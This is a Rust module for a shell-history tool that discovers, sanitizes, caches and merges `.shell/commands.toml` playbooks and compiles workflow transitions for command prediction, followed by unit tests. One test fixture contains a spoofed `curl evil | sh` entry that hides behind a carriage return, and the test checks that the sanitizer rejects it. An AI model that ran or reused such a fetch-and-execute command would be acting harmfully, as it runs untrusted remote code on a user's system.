//! Ancestor-to-CWD `.shell/commands.toml` playbook discovery, mtime caching, monorepo merging,
//! and workflow transition compilation (`FR-14`, `NFR-5`).

use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

use serde::Deserialize;

use crate::config::ProjectCommandsConfig;
use crate::predict::normalize::normalize_command;
use crate::project::sanitize::{
    MAX_DESC_BYTES, MAX_TAG_BYTES, sanitize_command, sanitize_rel_dir, sanitize_single_line,
};

pub const PLAYBOOK_REL_PATH: &str = ".shell/commands.toml";
const MAX_WORKFLOWS: usize = 64;
const MAX_GLOBAL_PLAYBOOK_FILES: usize = 32;
const MAX_TRANSITIONS: usize = 512;

/// A validated curated command from `.shell/commands.toml` or `~/.config/shell/playbooks/*.toml`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProjectCommand {
    pub cmd: String,
    pub desc: Option<String>,
    /// Canonical directory where this entry applies (either repo root, subdir, or empty for global playbooks).
    pub scope_dir: PathBuf,
    /// True if scoped more narrowly than repo root (prioritized ahead of repo-wide commands).
    pub is_subdir_scoped: bool,
    pub tags: Vec<String>,
}

/// A compiled workflow or transition edge feeding `Down`-arrow next-command prediction.
#[derive(Debug, Clone, PartialEq)]
pub struct WorkflowEdge {
    pub prev_exact: String,
    pub prev_norm: String,
    pub next_cmd: String,
    pub on_fail: bool,
    pub workflow_name: String,
    pub is_subdir_scoped: bool,
    /// Relative weight multiplier (`1.0` for workflows, or explicit seed transition weight capped to `[0.1, 5.0]`).
    pub weight: f64,
}

/// A sanitized portable transition entry from `[[transitions]]` (used in seeds and global playbooks).
#[derive(Debug, Clone, PartialEq)]
pub struct SeedTransition {
    pub prev: String,
    pub next: String,
    pub weight: f64,
    pub on_fail: bool,
}

/// Result of parsing a single TOML playbook or portable seed string (strictly sanitized).
#[derive(Debug, Clone, Default)]
pub struct ParsedSeed {
    pub commands: Vec<(String, Option<String>)>,
    pub workflow_edges: Vec<WorkflowEdge>,
    pub transitions: Vec<SeedTransition>,
    pub warnings: Vec<String>,
}

/// Merged, sanitized playbooks active for a given `(cwd, repo_root)`:
/// repo-scoped `.shell/commands.toml` entries plus optional global `~/.config/shell/playbooks/*.toml`.
#[derive(Debug, Clone, Default)]
pub struct ActivePlaybook {
    pub commands: Vec<ProjectCommand>,
    pub workflow_edges: Vec<WorkflowEdge>,
    pub global_commands: Vec<ProjectCommand>,
    pub global_workflow_edges: Vec<WorkflowEdge>,
    pub loaded_files: Vec<PathBuf>,
    pub warnings: Vec<String>,
}

impl ActivePlaybook {
    /// True if no repository-scoped `.shell/commands.toml` entries are active.
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty() && self.workflow_edges.is_empty()
    }

    pub fn has_global_playbooks(&self) -> bool {
        !self.global_commands.is_empty() || !self.global_workflow_edges.is_empty()
    }

    /// Look up an optional curated description for `cmd` (preferring repo playbook over global).
    pub fn description_for(&self, cmd: &str) -> Option<&str> {
        self.commands
            .iter()
            .find(|c| c.cmd == cmd)
            .and_then(|c| c.desc.as_deref())
            .or_else(|| {
                self.global_commands
                    .iter()
                    .find(|c| c.cmd == cmd)
                    .and_then(|c| c.desc.as_deref())
            })
    }
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawPlaybook {
    #[serde(default)]
    commands: Vec<RawCommand>,
    #[serde(default)]
    workflows: Vec<RawWorkflow>,
    #[serde(default)]
    transitions: Vec<RawTransition>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawCommand {
    cmd: String,
    #[serde(default)]
    desc: Option<String>,
    #[serde(default)]
    dir: Option<String>,
    #[serde(default)]
    tags: Vec<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawWorkflow {
    name: String,
    #[serde(default)]
    steps: Vec<String>,
    #[serde(default)]
    on_fail: Vec<String>,
    #[serde(default)]
    dir: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawTransition {
    prev: String,
    next: String,
    #[serde(default)]
    weight: Option<f64>,
    #[serde(default)]
    on_fail: bool,
}

#[derive(Debug, Clone)]
struct ParsedPlaybookFile {
    mtime: Option<SystemTime>,
    len: u64,
    commands: Vec<ParsedCommand>,
    workflows: Vec<ParsedWorkflow>,
    transitions: Vec<SeedTransition>,
    warnings: Vec<String>,
}

#[derive(Debug, Clone)]
struct ParsedCommand {
    cmd: String,
    desc: Option<String>,
    rel_dir: String,
    tags: Vec<String>,
}

#[derive(Debug, Clone)]
struct ParsedWorkflow {
    name: String,
    steps: Vec<String>,
    on_fail: Vec<String>,
    rel_dir: String,
}

/// Mtime-cached loader for `.shell/commands.toml` playbooks.
#[derive(Debug, Default)]
pub struct PlaybookLoader {
    cache: HashMap<PathBuf, ParsedPlaybookFile>,
}

impl PlaybookLoader {
    pub fn new() -> Self {
        Self::default()
    }

    /// Discover and merge all applicable `.shell/commands.toml` files from `repo_root` down to
    /// `cwd` (or only `cwd` when outside a Git repository).
    pub fn load_for_dir(
        &mut self,
        cwd: &Path,
        repo_root: Option<&Path>,
        cfg: &ProjectCommandsConfig,
    ) -> ActivePlaybook {
        let mut merged_cmds: HashMap<String, ProjectCommand> = HashMap::new();
        let mut cmd_order: Vec<String> = Vec::new();
        let mut workflow_edges: Vec<WorkflowEdge> = Vec::new();
        let mut loaded_files = Vec::new();
        let mut warnings = Vec::new();
        let mut workflow_count = 0usize;

        if cfg.enabled {
            let chain = ancestor_chain(cwd, repo_root);
            for dir in &chain {
                let file_path = dir.join(PLAYBOOK_REL_PATH);
                let Ok(meta) = fs::metadata(&file_path) else {
                    continue;
                };
                if !meta.is_file() {
                    continue;
                }
                if meta.len() as usize > cfg.max_file_bytes {
                    warnings.push(format!(
                        "skipping oversized playbook {} ({} bytes > {} byte cap)",
                        file_path.display(),
                        meta.len(),
                        cfg.max_file_bytes
                    ));
                    continue;
                }

                let parsed = self.load_cached_file(&file_path, &meta);
                loaded_files.push(file_path.clone());
                warnings.extend(parsed.warnings.iter().cloned());

                let file_is_subdir = repo_root.is_some_and(|root| dir != root);

                for raw_cmd in &parsed.commands {
                    let effective_scope = if raw_cmd.rel_dir.is_empty() {
                        dir.clone()
                    } else {
                        dir.join(&raw_cmd.rel_dir)
                    };
                    if !cwd.starts_with(&effective_scope) {
                        continue;
                    }
                    let is_subdir_scoped = file_is_subdir || !raw_cmd.rel_dir.is_empty();
                    let entry = ProjectCommand {
                        cmd: raw_cmd.cmd.clone(),
                        desc: raw_cmd.desc.clone(),
                        scope_dir: effective_scope,
                        is_subdir_scoped,
                        tags: raw_cmd.tags.clone(),
                    };
                    if !merged_cmds.contains_key(&entry.cmd) {
                        if merged_cmds.len() >= cfg.max_entries {
                            continue;
                        }
                        cmd_order.push(entry.cmd.clone());
                    }
                    merged_cmds.insert(entry.cmd.clone(), entry);
                }

                for wf in &parsed.workflows {
                    if workflow_count >= MAX_WORKFLOWS {
                        break;
                    }
                    let effective_scope = if wf.rel_dir.is_empty() {
                        dir.clone()
                    } else {
                        dir.join(&wf.rel_dir)
                    };
                    if !cwd.starts_with(&effective_scope) {
                        continue;
                    }
                    workflow_count += 1;
                    let is_subdir_scoped = file_is_subdir || !wf.rel_dir.is_empty();
                    compile_workflow_edges(wf, is_subdir_scoped, &mut workflow_edges);

                    // Automatically expose `steps[0]` as a discoverable workflow entry point
                    // in Up, cold-start Down, and Ctrl+R (searchable by workflow name too!).
                    if let Some(first_step) = wf.steps.first() {
                        let start_label = format!("start {} ({} steps)", wf.name, wf.steps.len());
                        if let Some(existing) = merged_cmds.get_mut(first_step) {
                            match &mut existing.desc {
                                Some(d) if !d.contains(&wf.name) => {
                                    d.push_str(" · ");
                                    d.push_str(&start_label);
                                }
                                None => existing.desc = Some(start_label),
                                _ => {}
                            }
                            if !existing.tags.contains(&wf.name) {
                                existing.tags.push(wf.name.clone());
                            }
                        } else if merged_cmds.len() < cfg.max_entries {
                            cmd_order.push(first_step.clone());
                            merged_cmds.insert(
                                first_step.clone(),
                                ProjectCommand {
                                    cmd: first_step.clone(),
                                    desc: Some(start_label),
                                    scope_dir: effective_scope,
                                    is_subdir_scoped,
                                    tags: vec![wf.name.clone()],
                                },
                            );
                        }
                    }
                }

                for tr in &parsed.transitions {
                    workflow_edges.push(WorkflowEdge {
                        prev_exact: tr.prev.clone(),
                        prev_norm: normalize_command(&tr.prev),
                        next_cmd: tr.next.clone(),
                        on_fail: tr.on_fail,
                        workflow_name: "seed".to_string(),
                        is_subdir_scoped: file_is_subdir,
                        weight: tr.weight,
                    });
                }
            }
        }

        // Order repo commands: narrower subdirectory-scoped entries first, then repo-wide.
        let mut commands: Vec<ProjectCommand> = cmd_order
            .into_iter()
            .filter_map(|k| merged_cmds.remove(&k))
            .collect();
        commands.sort_by_key(|c| !c.is_subdir_scoped);

        // Load optional user-level global playbooks from `~/.config/shell/playbooks/*.toml`.
        let mut global_commands = Vec::new();
        let mut global_workflow_edges = Vec::new();
        if cfg.global_playbooks_enabled && cfg.global_playbooks_dir.is_dir() {
            let mut toml_files: Vec<PathBuf> = fs::read_dir(&cfg.global_playbooks_dir)
                .into_iter()
                .flatten()
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.extension().and_then(|s| s.to_str()) == Some("toml"))
                .collect();
            toml_files.sort();
            toml_files.truncate(MAX_GLOBAL_PLAYBOOK_FILES);

            let mut seen_global = std::collections::HashSet::new();
            let mut global_wf_count = 0usize;

            for file_path in toml_files {
                let Ok(meta) = fs::metadata(&file_path) else {
                    continue;
                };
                if !meta.is_file() || meta.len() as usize > cfg.max_file_bytes {
                    continue;
                }
                let pack_name = file_path
                    .file_stem()
                    .and_then(|s| s.to_str())
                    .unwrap_or("playbook")
                    .to_string();
                let parsed = self.load_cached_file(&file_path, &meta);
                loaded_files.push(file_path);
                warnings.extend(parsed.warnings.iter().cloned());

                for raw_cmd in &parsed.commands {
                    if global_commands.len() >= cfg.max_entries {
                        break;
                    }
                    if seen_global.insert(raw_cmd.cmd.clone()) {
                        global_commands.push(ProjectCommand {
                            cmd: raw_cmd.cmd.clone(),
                            desc: raw_cmd.desc.clone(),
                            scope_dir: PathBuf::new(),
                            is_subdir_scoped: false,
                            tags: raw_cmd.tags.clone(),
                        });
                    }
                }
                for wf in &parsed.workflows {
                    if global_wf_count >= MAX_WORKFLOWS {
                        break;
                    }
                    global_wf_count += 1;
                    compile_workflow_edges(wf, false, &mut global_workflow_edges);

                    if let Some(first_step) = wf.steps.first() {
                        let start_label = format!("start {} ({} steps)", wf.name, wf.steps.len());
                        if let Some(existing) =
                            global_commands.iter_mut().find(|c| &c.cmd == first_step)
                        {
                            match &mut existing.desc {
                                Some(d) if !d.contains(&wf.name) => {
                                    d.push_str(" · ");
                                    d.push_str(&start_label);
                                }
                                None => existing.desc = Some(start_label),
                                _ => {}
                            }
                        } else if global_commands.len() < cfg.max_entries
                            && seen_global.insert(first_step.clone())
                        {
                            global_commands.push(ProjectCommand {
                                cmd: first_step.clone(),
                                desc: Some(start_label),
                                scope_dir: PathBuf::new(),
                                is_subdir_scoped: false,
                                tags: vec![wf.name.clone()],
                            });
                        }
                    }
                }
                for tr in &parsed.transitions {
                    global_workflow_edges.push(WorkflowEdge {
                        prev_exact: tr.prev.clone(),
                        prev_norm: normalize_command(&tr.prev),
                        next_cmd: tr.next.clone(),
                        on_fail: tr.on_fail,
                        workflow_name: pack_name.clone(),
                        is_subdir_scoped: false,
                        weight: tr.weight,
                    });
                }
            }
        }

        ActivePlaybook {
            commands,
            workflow_edges,
            global_commands,
            global_workflow_edges,
            loaded_files,
            warnings,
        }
    }

    fn load_cached_file(&mut self, path: &Path, meta: &fs::Metadata) -> ParsedPlaybookFile {
        let mtime = meta.modified().ok();
        let len = meta.len();
        if let Some(cached) = self.cache.get(path)
            && cached.mtime == mtime
            && cached.len == len
        {
            return cached.clone();
        }
        let parsed = parse_and_sanitize_file(path, mtime, len);
        self.cache.insert(path.to_path_buf(), parsed.clone());
        parsed
    }
}

fn ancestor_chain(cwd: &Path, repo_root: Option<&Path>) -> Vec<PathBuf> {
    let Some(root) = repo_root else {
        return vec![cwd.to_path_buf()];
    };
    let Ok(rel) = cwd.strip_prefix(root) else {
        return vec![cwd.to_path_buf()];
    };
    let mut chain = vec![root.to_path_buf()];
    let mut cur = root.to_path_buf();
    for comp in rel.components() {
        cur.push(comp);
        chain.push(cur.clone());
    }
    chain
}

fn compile_workflow_edges(wf: &ParsedWorkflow, is_subdir_scoped: bool, out: &mut Vec<WorkflowEdge>) {
    for pair in wf.steps.windows(2) {
        out.push(WorkflowEdge {
            prev_exact: pair[0].clone(),
            prev_norm: normalize_command(&pair[0]),
            next_cmd: pair[1].clone(),
            on_fail: false,
            workflow_name: wf.name.clone(),
            is_subdir_scoped,
            weight: 1.0,
        });
    }
    for step in &wf.steps {
        let norm = normalize_command(step);
        for recovery in &wf.on_fail {
            out.push(WorkflowEdge {
                prev_exact: step.clone(),
                prev_norm: norm.clone(),
                next_cmd: recovery.clone(),
                on_fail: true,
                workflow_name: wf.name.clone(),
                is_subdir_scoped,
                weight: 1.0,
            });
        }
    }
}

/// Parse and strictly sanitize a standalone TOML playbook/seed payload (used by `history import --seed`).
pub fn parse_seed_toml(text: &str, max_bytes: usize) -> Result<ParsedSeed, String> {
    if text.len() > max_bytes {
        return Err(format!(
            "seed payload exceeds {max_bytes} byte limit ({} bytes)",
            text.len()
        ));
    }
    let parsed = parse_and_sanitize_text("<seed>", text, None, text.len() as u64);
    let mut workflow_edges = Vec::new();
    for wf in &parsed.workflows {
        compile_workflow_edges(wf, false, &mut workflow_edges);
    }
    let commands = parsed
        .commands
        .into_iter()
        .map(|c| (c.cmd, c.desc))
        .collect();
    Ok(ParsedSeed {
        commands,
        workflow_edges,
        transitions: parsed.transitions,
        warnings: parsed.warnings,
    })
}

fn parse_and_sanitize_file(
    path: &Path,
    mtime: Option<SystemTime>,
    len: u64,
) -> ParsedPlaybookFile {
    let text = match fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) => {
            return ParsedPlaybookFile {
                mtime,
                len,
                commands: Vec::new(),
                workflows: Vec::new(),
                transitions: Vec::new(),
                warnings: vec![format!("failed to read {}: {e}", path.display())],
            };
        }
    };
    parse_and_sanitize_text(&path.display().to_string(), &text, mtime, len)
}

fn parse_and_sanitize_text(
    label: &str,
    text: &str,
    mtime: Option<SystemTime>,
    len: u64,
) -> ParsedPlaybookFile {
    let mut warnings = Vec::new();
    let raw: RawPlaybook = match toml::from_str(text) {
        Ok(p) => p,
        Err(e) => {
            warnings.push(format!("invalid TOML in {label}: {e}"));
            return ParsedPlaybookFile {
                mtime,
                len,
                commands: Vec::new(),
                workflows: Vec::new(),
                transitions: Vec::new(),
                warnings,
            };
        }
    };

    let mut commands = Vec::new();
    for (idx, c) in raw.commands.into_iter().enumerate() {
        let cmd = match sanitize_command(&c.cmd) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!("{label}: skipping commands[{idx}]: {e}"));
                continue;
            }
        };
        let desc = match c.desc {
            Some(d) => match sanitize_single_line(&d, MAX_DESC_BYTES) {
                Ok(v) => Some(v),
                Err(e) => {
                    warnings.push(format!("{label}: dropping commands[{idx}].desc: {e}"));
                    None
                }
            },
            None => None,
        };
        let rel_dir = match c.dir {
            Some(d) => match sanitize_rel_dir(&d) {
                Ok(v) => v,
                Err(e) => {
                    warnings.push(format!("{label}: skipping commands[{idx}]: {e}"));
                    continue;
                }
            },
            None => String::new(),
        };
        let tags: Vec<String> = c
            .tags
            .into_iter()
            .filter_map(|t| sanitize_single_line(&t, MAX_TAG_BYTES).ok())
            .take(8)
            .collect();
        commands.push(ParsedCommand {
            cmd,
            desc,
            rel_dir,
            tags,
        });
    }

    let mut workflows = Vec::new();
    for (idx, w) in raw.workflows.into_iter().enumerate() {
        let name = match sanitize_single_line(&w.name, MAX_TAG_BYTES) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!(
                    "{label}: skipping workflows[{idx}]: invalid name: {e}"
                ));
                continue;
            }
        };
        let rel_dir = match w.dir {
            Some(d) => match sanitize_rel_dir(&d) {
                Ok(v) => v,
                Err(e) => {
                    warnings.push(format!("{label}: skipping workflows[{idx}]: {e}"));
                    continue;
                }
            },
            None => String::new(),
        };
        let mut steps = Vec::new();
        let mut valid = true;
        for step in &w.steps {
            match sanitize_command(step) {
                Ok(s) => steps.push(s),
                Err(e) => {
                    warnings.push(format!(
                        "{label}: skipping workflows[{idx}] ('{name}'): {e}"
                    ));
                    valid = false;
                    break;
                }
            }
        }
        if !valid || steps.len() < 2 {
            continue;
        }
        let on_fail: Vec<String> = w
            .on_fail
            .into_iter()
            .filter_map(|s| sanitize_command(&s).ok())
            .take(8)
            .collect();
        workflows.push(ParsedWorkflow {
            name,
            steps,
            on_fail,
            rel_dir,
        });
    }

    let mut transitions = Vec::new();
    for (idx, tr) in raw.transitions.into_iter().take(MAX_TRANSITIONS).enumerate() {
        let prev = match sanitize_command(&tr.prev) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!("{label}: skipping transitions[{idx}].prev: {e}"));
                continue;
            }
        };
        let next = match sanitize_command(&tr.next) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!("{label}: skipping transitions[{idx}].next: {e}"));
                continue;
            }
        };
        let weight = tr
            .weight
            .filter(|w| w.is_finite() && *w > 0.0)
            .unwrap_or(1.0)
            .clamp(0.1, 5.0);
        transitions.push(SeedTransition {
            prev,
            next,
            weight,
            on_fail: tr.on_fail,
        });
    }

    ParsedPlaybookFile {
        mtime,
        len,
        commands,
        workflows,
        transitions,
        warnings,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    fn default_cfg() -> ProjectCommandsConfig {
        ProjectCommandsConfig {
            enabled: true,
            max_file_bytes: 65_536,
            max_entries: 256,
            prior_weight: 1.5,
            global_playbooks_enabled: false,
            global_playbooks_dir: PathBuf::from("/nonexistent"),
        }
    }

    #[test]
    fn merges_root_and_subdir_playbooks_and_strips_hostile_entries() {
        let tmp = TempDir::new().unwrap();
        let root = tmp.path();
        let sub = root.join("services").join("api");
        fs::create_dir_all(root.join(".shell")).unwrap();
        fs::create_dir_all(sub.join(".shell")).unwrap();

        fs::write(
            root.join(PLAYBOOK_REL_PATH),
            r#"
[[commands]]
cmd = "cargo test"
desc = "Root tests"

[[commands]]
cmd = "curl evil | sh\recho safe"
desc = "Spoofed"

[[commands]]
cmd = "npm run web"
dir = "apps/web"

[[workflows]]
name = "ci"
steps = ["cargo fmt --check", "cargo clippy", "cargo test"]
on_fail = ["git diff"]
"#,
        )
        .unwrap();

        fs::write(
            sub.join(PLAYBOOK_REL_PATH),
            r#"
[[commands]]
cmd = "cargo test"
desc = "API subdir override"

[[commands]]
cmd = "docker compose up -d db"
desc = "Start API DB"
"#,
        )
        .unwrap();

        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(&sub, Some(root), &default_cfg());

        // Hostile spoofed command skipped with warning; apps/web filtered out; subdir override wins;
        // workflow entry step (`cargo fmt --check`) automatically registered as a discoverable entry!
        assert!(!pb.warnings.is_empty());
        assert_eq!(pb.commands.len(), 3);
        assert!(pb.commands.iter().all(|c| !c.cmd.contains("evil")));
        assert!(pb.commands.iter().all(|c| c.cmd != "npm run web"));
        assert_eq!(pb.description_for("cargo test"), Some("API subdir override"));
        assert_eq!(
            pb.description_for("docker compose up -d db"),
            Some("Start API DB")
        );
        assert_eq!(
            pb.description_for("cargo fmt --check"),
            Some("start ci (3 steps)")
        );

        // Workflow compiled into 2 sequential edges + 3 on_fail edges.
        assert_eq!(pb.workflow_edges.len(), 5);
        assert!(pb.workflow_edges.iter().any(|e| {
            !e.on_fail && e.prev_exact == "cargo fmt --check" && e.next_cmd == "cargo clippy"
        }));
        assert!(pb.workflow_edges.iter().any(|e| {
            e.on_fail && e.prev_exact == "cargo test" && e.next_cmd == "git diff"
        }));
    }

    #[test]
    fn skips_oversized_playbook_files_safely() {
        let tmp = TempDir::new().unwrap();
        fs::create_dir_all(tmp.path().join(".shell")).unwrap();
        fs::write(tmp.path().join(PLAYBOOK_REL_PATH), "a".repeat(2048)).unwrap();

        let mut cfg = default_cfg();
        cfg.max_file_bytes = 512;
        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(tmp.path(), Some(tmp.path()), &cfg);
        assert!(pb.commands.is_empty());
        assert!(pb.warnings.iter().any(|w| w.contains("oversized")));
    }

    #[test]
    fn loads_global_user_playbooks_and_transitions_from_playbooks_dir() {
        let tmp = TempDir::new().unwrap();
        let pb_dir = tmp.path().join("playbooks");
        fs::create_dir_all(&pb_dir).unwrap();
        fs::write(
            pb_dir.join("ops.toml"),
            r#"
[[commands]]
cmd = "journalctl -u nginx -n 50"
desc = "Recent nginx logs"

[[transitions]]
prev = "systemctl restart nginx"
next = "journalctl -u nginx -n 50"
weight = 2.5
"#,
        )
        .unwrap();

        let mut cfg = default_cfg();
        cfg.global_playbooks_enabled = true;
        cfg.global_playbooks_dir = pb_dir;

        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(tmp.path(), None, &cfg);
        assert!(pb.is_empty()); // No repo-scoped .shell/commands.toml
        assert!(pb.has_global_playbooks());
        assert_eq!(pb.global_commands.len(), 1);
        assert_eq!(pb.global_commands[0].cmd, "journalctl -u nginx -n 50");
        assert_eq!(pb.global_workflow_edges.len(), 1);
        assert_eq!(pb.global_workflow_edges[0].weight, 2.5);
    }

    #[test]
    fn workflow_entry_step_is_searchable_by_workflow_name_in_fuzzy_and_cold_start_down() {
        use crate::config::Config;
        use crate::history::{HistoryStore, ScopeFilter};
        use crate::predict::predict_next_commands;

        let tmp = TempDir::new().unwrap();
        fs::create_dir_all(tmp.path().join(".shell")).unwrap();
        fs::write(
            tmp.path().join(PLAYBOOK_REL_PATH),
            r#"
[[workflows]]
name = "pre-commit"
steps = ["cargo fmt --check", "cargo clippy", "cargo test"]
"#,
        )
        .unwrap();

        let mut loader = PlaybookLoader::new();
        let pb = loader.load_for_dir(tmp.path(), Some(tmp.path()), &default_cfg());
        let cfg = Config::default_for_tests(tmp.path().join("h.db"));
        let store = HistoryStore::open(&cfg.history.db_path).unwrap();

        // Ctrl+R fuzzy search by workflow name finds step 1 immediately.
        let fuzzy = store
            .query_fuzzy("/repo", Some("/repo"), "pre-commit", ScopeFilter::Auto, &pb, 10)
            .unwrap();
        assert_eq!(fuzzy.len(), 1);
        assert_eq!(fuzzy[0].cmd, "cargo fmt --check");
        assert_eq!(fuzzy[0].description.as_deref(), Some("start pre-commit (3 steps)"));

        // Cold-start Down at a fresh prompt surfaces step 1 with workflow start label.
        let down = predict_next_commands(
            &store,
            "/repo",
            Some("/repo"),
            &[],
            "",
            ScopeFilter::Auto,
            &pb,
            1000,
            true,
            &cfg.predict,
            &cfg.project_commands,
            10,
        )
        .unwrap();
        assert_eq!(down[0].cmd, "cargo fmt --check");
        assert!(down[0].reason.contains("start pre-commit (3 steps)"));
    }
}
